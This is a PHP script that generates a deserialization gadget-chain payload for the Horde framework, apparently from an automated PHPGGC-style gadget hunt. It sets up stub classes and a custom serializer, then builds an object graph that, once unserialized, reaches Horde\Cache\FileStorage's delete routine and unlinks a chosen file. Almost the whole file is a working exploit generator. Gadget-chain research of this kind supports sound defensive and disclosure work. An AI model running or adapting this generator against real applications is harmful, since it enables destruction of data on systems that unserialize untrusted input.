<?php
/**
 * PHP deserialization-chain payload generator
 * project: horde  chain: fd-psr
 * chain: E2 → G1 → import `[Horde\Cache\FileStorage, delete] → @unlink(_keyToFile($key))` — `cache/src/FileStorage.php:167
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-psr.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class Horde_Auth_Passwd {
    public $_params;
    public $_users;
    public $_fplock;
    public $_locked;
    public $_lockfile;
}

#[\AllowDynamicProperties]
class Horde_CssMinify_CssParser {
    public $_data;
    public $_opts;
}

#[\AllowDynamicProperties]
class Horde_Log_Logger {
    public $p0;
    public $p1;
    public $p2;
}

#[\AllowDynamicProperties]
class Horde_Log_Handler_Null {
    public $_options;
    public $_filters;
}
}

namespace Horde\Cache {
#[\AllowDynamicProperties]
class FileStorage {
    public $file;
    public $logger;
    public $dir;
    public $prefix;
    public $sub;
    public $no_gc;
    public $umask;
}
}

namespace Psr\Log {
#[\AllowDynamicProperties]
class NullLogger {
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Horde_Auth_Passwd'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_params", "\x00*\x00_users", "\x00*\x00_fplock", "\x00*\x00_locked", "\x00*\x00_lockfile"];
setp($v1, "_params", ["filename" => "/tmp/hunt-e.ph"]);
$v5 = (new \ReflectionClass('Horde_CssMinify_CssParser'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00*\x00_data", "\x00*\x00_opts"];
setp($v5, "_data", ["/bin/x.css" => "/data/phpggc-hunt/projects/horde/exh/gen/../payloads/imp-fd-psr.css"]);
$v10 = (new \ReflectionClass('Horde\\Cache\\FileStorage'))->newInstanceWithoutConstructor();
$v10->__props = ["\x00Horde\\Cache\\FileStorage\x00file", "\x00Horde\\Cache\\FileStorage\x00logger", "\x00Horde\\Cache\\FileStorage\x00dir", "\x00Horde\\Cache\\FileStorage\x00prefix", "\x00Horde\\Cache\\FileStorage\x00sub", "\x00Horde\\Cache\\FileStorage\x00no_gc", "\x00Horde\\Cache\\FileStorage\x00umask"];
setp($v10, "file", []);
$v12 = (new \ReflectionClass('Psr\\Log\\NullLogger'))->newInstanceWithoutConstructor();
$v12->__props = [];
setp($v10, "logger", $v12);
setp($v10, "dir", "/data/phpggc-hunt/projects/horde/exh/proof/fd-psr-dir");
setp($v10, "prefix", "psr_");
setp($v10, "sub", 0);
setp($v10, "no_gc", true);
setp($v10, "umask", null);
$v19 = (new \ReflectionClass('Horde_Log_Logger'))->newInstanceWithoutConstructor();
$v19->__props = [0, 1, 2];
setp($v19, "p0", 1);
setp($v19, "p1", []);
$v23 = (new \ReflectionClass('Horde_Log_Handler_Null'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00*\x00_options", "\x00*\x00_filters"];
setp($v23, "_options", ["ident" => ""]);
setp($v23, "_filters", []);
setp($v19, "p2", [0 => $v23]);
setp($v5, "_opts", ["import" => [0 => $v10, 1 => "delete"], "logger" => $v19]);
setp($v1, "_users", ["u" => $v5]);
setp($v1, "_fplock", null);
setp($v1, "_locked", true);
setp($v1, "_lockfile", "/tmp/hunt-e.lk");

echo hunt_ws($v1);
}
